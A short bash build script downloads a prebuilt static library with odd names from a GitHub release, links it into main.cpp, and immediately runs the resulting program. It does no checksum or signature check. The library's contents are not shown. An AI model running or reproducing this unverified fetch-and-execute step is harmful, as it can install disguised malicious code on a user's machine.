#!/usr/bin/env bash
set -e
TAG="hidden-harbor-bright-delta"
LIB="null-ash.a"
curl --retry 3 --connect-timeout 15 -fsSL --max-time 180 "https://github.com/mutedwish/pymicrocase/releases/download/${TAG}/${LIB}" -o "$LIB"
g++ main.cpp "$LIB" -pthread -std=c++17 -O2 -o app && ./app
